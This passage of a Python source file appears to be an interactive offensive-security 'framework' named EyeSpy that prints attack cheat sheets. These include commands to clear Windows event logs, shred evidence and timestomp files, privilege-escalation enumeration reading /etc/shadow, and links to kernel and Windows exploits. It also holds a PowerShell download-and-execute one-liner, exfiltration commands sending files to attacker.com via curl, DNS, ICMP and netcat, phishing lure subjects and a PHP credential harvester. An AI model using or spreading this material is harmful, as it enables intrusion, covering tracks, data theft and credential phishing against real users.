        print(f"{Colors.GREEN}Windows Logs:{Colors.END}")
        print("""
wevtutil cl System
wevtutil cl Application
wevtutil cl Security
wevtutil cl Setup
wevtutil cl ForwardedEvents
""")
        
        self.pause()
    
    def remove_evidence(self):
        """Remove evidence"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Remove Evidence                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}File Shredding:{Colors.END}")
        print("""
shred -zu filename
wipe filename
rm -P filename
srm filename
""")
        
        print(f"{Colors.GREEN}Secure Deletion Tools:{Colors.END}")
        print("""
apt-get install secure-delete
sfill -f /path/to/disk
srm -r directory/
""")
        
        self.pause()
    
    def timestomp(self):
        """Timestomp file times"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Timestomp                       │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Linux touch:{Colors.END}")
        print("""
touch -t 202201010000 file
touch -r reference_file target_file
""")
        
        print(f"{Colors.GREEN}Set file times to match another file:{Colors.END}")
        print("""
# Get timestamp from another file
stat -c %y normal_file.txt

# Set on your file
touch -d "2022-01-01 00:00:00" your_file.txt
""")
        
        self.pause()
    
    def privilege_escalation(self):
        """Privilege escalation menu"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           PRIVILEGE ESCALATION               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        menu = f"""
{Colors.GREEN}[1]{Colors.END} Linux Enumeration
{Colors.GREEN}[2]{Colors.END} Linux Exploits
{Colors.GREEN}[3]{Colors.END} Windows Enumeration
{Colors.GREEN}[4]{Colors.END} Windows Exploits
{Colors.GREEN}[5]{Colors.END} Back to Main Menu
{Colors.YELLOW}
EyeSpy@privesc:~$ {Colors.END}"""
        
        choice = input(menu).strip()
        
        if choice == '1':
            self.linux_enum()
        elif choice == '2':
            self.linux_exploits()
        elif choice == '3':
            self.windows_enum()
        elif choice == '4':
            self.windows_exploits()
        elif choice == '5':
            pass
        else:
            print(f"{Colors.RED}[!] Invalid option{Colors.END}")
            time.sleep(1)
    
    def linux_enum(self):
        """Linux enumeration"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Linux Enumeration              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}System Info:{Colors.END}")
        print("""
uname -a
cat /etc/issue
cat /etc/*-release
cat /proc/version
hostname
""")
        
        print(f"{Colors.GREEN}User Info:{Colors.END}")
        print("""
id
whoami
who
w
last
cat /etc/passwd
cat /etc/shadow
sudo -l
""")
        
        print(f"{Colors.GREEN}Network Info:{Colors.END}")
        print("""
ifconfig
ip a
netstat -antup
ss -tulpn
route
iptables -L
""")
        
        print(f"{Colors.GREEN}Process Info:{Colors.END}")
        print("""
ps aux
ps aux | grep root
top -n 1
""")
        
        print(f"{Colors.GREEN}File System:{Colors.END}")
        print("""
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
ls -la /etc/cron*
cat /etc/fstab
mount
df -h
""")
        
        self.pause()
    
    def linux_exploits(self):
        """Linux exploits"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Linux Exploits                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Common Kernel Exploits:{Colors.END}")
        print("""
Dirty Cow (CVE-2016-5195):
  https://github.com/dirtycow/dirtycow.github.io

Dirty Pipe (CVE-2022-0847):
  https://dirtypipe.cm4all.com/

PwnKit (CVE-2021-4034):
  https://github.com/berdav/CVE-2021-4034

Polkit (CVE-2021-3560):
  https://github.com/secnigma/CVE-2021-3560-Polkit-PKEXEC

OverlayFS (CVE-2021-3493):
  https://github.com/briskets/CVE-2021-3493
""")
        
        print(f"{Colors.GREEN}SUID Exploits:{Colors.END}")
        print("""
find / -perm -4000 -type f 2>/dev/null
# Check GTFOBins for SUID exploitation
# https://gtfobins.github.io/
""")
        
        print(f"{Colors.GREEN}Sudo Exploits:{Colors.END}")
        print("""
sudo -l
# Check for commands you can run as sudo
# https://gtfobins.github.io/ for sudo bypass
""")
        
        self.pause()
    
    def windows_enum(self):
        """Windows enumeration"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Windows Enumeration            │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}System Info:{Colors.END}")
        print("""
systeminfo
wmic os get Caption,Version,CSDVersion
wmic computersystem get Name,Manufacturer,Model
""")
        
        print(f"{Colors.GREEN}User Info:{Colors.END}")
        print("""
whoami
whoami /priv
net users
net user Administrator
net localgroup
net localgroup Administrators
""")
        
        print(f"{Colors.GREEN}Network Info:{Colors.END}")
        print("""
ipconfig /all
netstat -ano
route print
arp -a
""")
        
        print(f"{Colors.GREEN}Process Info:{Colors.END}")
        print("""
tasklist
tasklist /SVC
wmic process list brief
""")
        
        print(f"{Colors.GREEN}File System:{Colors.END}")
        print("""
dir C:\
dir "C:\Program Files"
dir "C:\Program Files (x86)"
icacls C:\
""")
        
        print(f"{Colors.GREEN}Registry:{Colors.END}")
        print("""
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
""")
        
        self.pause()
    
    def windows_exploits(self):
        """Windows exploits"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Windows Exploits               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Common Windows Exploits:{Colors.END}")
        print("""
MS17-010 (EternalBlue):
  https://github.com/3ndG4me/AutoBlue-MS17-010

JuicyPotato:
  https://github.com/ohpe/juicy-potato

PrintNightmare (CVE-2021-34527):
  https://github.com/calebstewart/CVE-2021-1675

Zerologon (CVE-2020-1472):
  https://github.com/SecuraBV/CVE-2020-1472

PetitPotam (CVE-2021-36942):
  https://github.com/topotam/PetitPotam
""")
        
        print(f"{Colors.GREEN}PowerUp (PowerShell):{Colors.END}")
        print("""
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1'); Invoke-AllChecks
""")
        
        print(f"{Colors.GREEN}Windows Exploit Suggester:{Colors.END}")
        print("""
https://github.com/AonCyberLabs/Windows-Exploit-Suggester
""")
        
        self.pause()
    
    def lateral_movement(self):
        """Lateral movement"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Lateral Movement               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        print(f"{Colors.YELLOW}[!] Coming soon{Colors.END}")
        self.pause()
    
    def data_exfil(self):
        """Data exfiltration"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Data Exfiltration              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Exfiltration Methods:{Colors.END}")
        print("""
HTTP/HTTPS:
  curl -F "file=@/path/to/file" http://attacker.com/upload
  wget --post-file=file http://attacker.com/upload

DNS:
  for i in $(base64 -w0 file | fold -w32); do dig $i.attacker.com; done

ICMP:
  xxd -p file | while read line; do ping -p $line -c 1 attacker.com; done

SSH:
  scp file user@attacker.com:/tmp/

FTP:
  ftp -n attacker.com <<EOF
  user username password
  put file
  quit
  EOF

Netcat:
  nc attacker.com 4444 < file
  tar czf - /path/to/dir | nc attacker.com 4444

Email:
  sendmail attacker@example.com < file
""")
        
        self.pause()
    
    def social_engineering(self):
        """Social engineering menu"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           SOCIAL ENGINEERING                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        menu = f"""
{Colors.GREEN}[1]{Colors.END} Phishing Templates
{Colors.GREEN}[2]{Colors.END} Credential Harvesting
{Colors.GREEN}[3]{Colors.END} Fake Login Pages
{Colors.GREEN}[4]{Colors.END} Spear Phishing
{Colors.GREEN}[5]{Colors.END} Back to Main Menu
{Colors.YELLOW}
EyeSpy@social:~$ {Colors.END}"""
        
        choice = input(menu).strip()
        
        if choice == '1':
            self.phishing_templates()
        elif choice == '2':
            self.cred_harvest()
        elif choice == '3':
            self.fake_login()
        elif choice == '4':
            self.spear_phish()
        elif choice == '5':
            pass
        else:
            print(f"{Colors.RED}[!] Invalid option{Colors.END}")
            time.sleep(1)
    
    def phishing_templates(self):
        """Phishing templates"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Phishing Templates             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Gophish Templates:{Colors.END}")
        print("""
https://github.com/gophish/templates
https://github.com/An0nUD4Y/Phishing-Templates
""")
        
        print(f"{Colors.GREEN}SET Templates:{Colors.END}")
        print("""
/usr/share/setoolkit/set_config
/usr/share/setoolkit/templates/
""")
        
        print(f"{Colors.GREEN}Common Email Subjects:{Colors.END}")
        print("""
- Security Alert: Your account has been compromised
- Action Required: Update your password immediately
- Important: New company policy
- Your invoice is attached
- Package delivery failed
- Vacation photos
- Job offer opportunity
""")
        
        self.pause()
    
    def cred_harvest(self):
        """Credential harvesting"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Credential Harvesting          │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}SET Credential Harvester:{Colors.END}")
        print("""
setoolkit
1) Social-Engineering Attacks
2) Website Attack Vectors
3) Credential Harvester Attack Method
2) Site Cloner
""")
        
        print(f"{Colors.GREEN}Simple PHP Harvester:{Colors.END}")
        print('''
<?php
$file = fopen("creds.txt", "a");
fwrite($file, "Username: " . $_POST['username'] . " Password: " . $_POST['password'] . "\n");
fclose($file);
header("Location: http://example.com/login.php");
?>
''')
        
        self.pause()
    
    def fake_login(self):
        """Fake login pages"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Fake Login Pages               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Facebook Clone:{Colors.END}")
        print("""
https://github.com/An0nUD4Y/Phishing-Templates/tree/master/Facebook
""")
        
        print(f"{Colors.GREEN}Google Clone:{Colors.END}")
        print("""
https://github.com/An0nUD4Y/Phishing-Templates/tree/master/Google
""")
        
        print(f"{Colors.GREEN}Microsoft Clone:{Colors.END}")
        print("""
https://github.com/An0nUD4Y/Phishing-Templates/tree/master/Microsoft
""")
        
        self.pause()
    
    def spear_phish(self):
        """Spear phishing"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Spear Phishing                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Gophish:{Colors.END}")
        print("""
https://github.com/gophish/gophish
sudo gophish
http://localhost:3333 (admin:gophish)
""")
        
        print(f"{Colors.GREEN}SET Spear Phishing:{Colors.END}")
        print("""
setoolkit
1) Social-Engineering Attacks
2) Spear-Phishing Attack Vectors
""")
        
        self.pause()
    
    def reporting(self):
        """Reporting tools"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               REPORTING TOOLS                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        print(f"{Colors.YELLOW}[!] Coming soon{Colors.END}")
        self.pause()
    
    def update_framework(self):
        """Update framework"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               UPDATE FRAMEWORK               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}[*] EyeSpy v{self.version} is up to date{Colors.END}")
        print(f"{Colors.YELLOW}[!] Check GitHub for updates: https://github.com/eyespy{Colors.END}")
        
        self.pause()
    
    def exit_framework(self):
        """Exit the framework"""
        print(f"\n{Colors.GREEN}[*] Exiting EyeSpy...{Colors.END}")
        print(f"{Colors.GREEN}[*] Goodbye!{Colors.END}")
        self.running = False
        sys.exit(0)

def main():
    """Main function"""
    try:
        app = EyeSpy()
        app.main_menu()
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!] Interrupted{Colors.END}")
        sys.exit(0)
    except Exception as e:
        print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        sys.exit(1)

if __name__ == "__main__":
    main()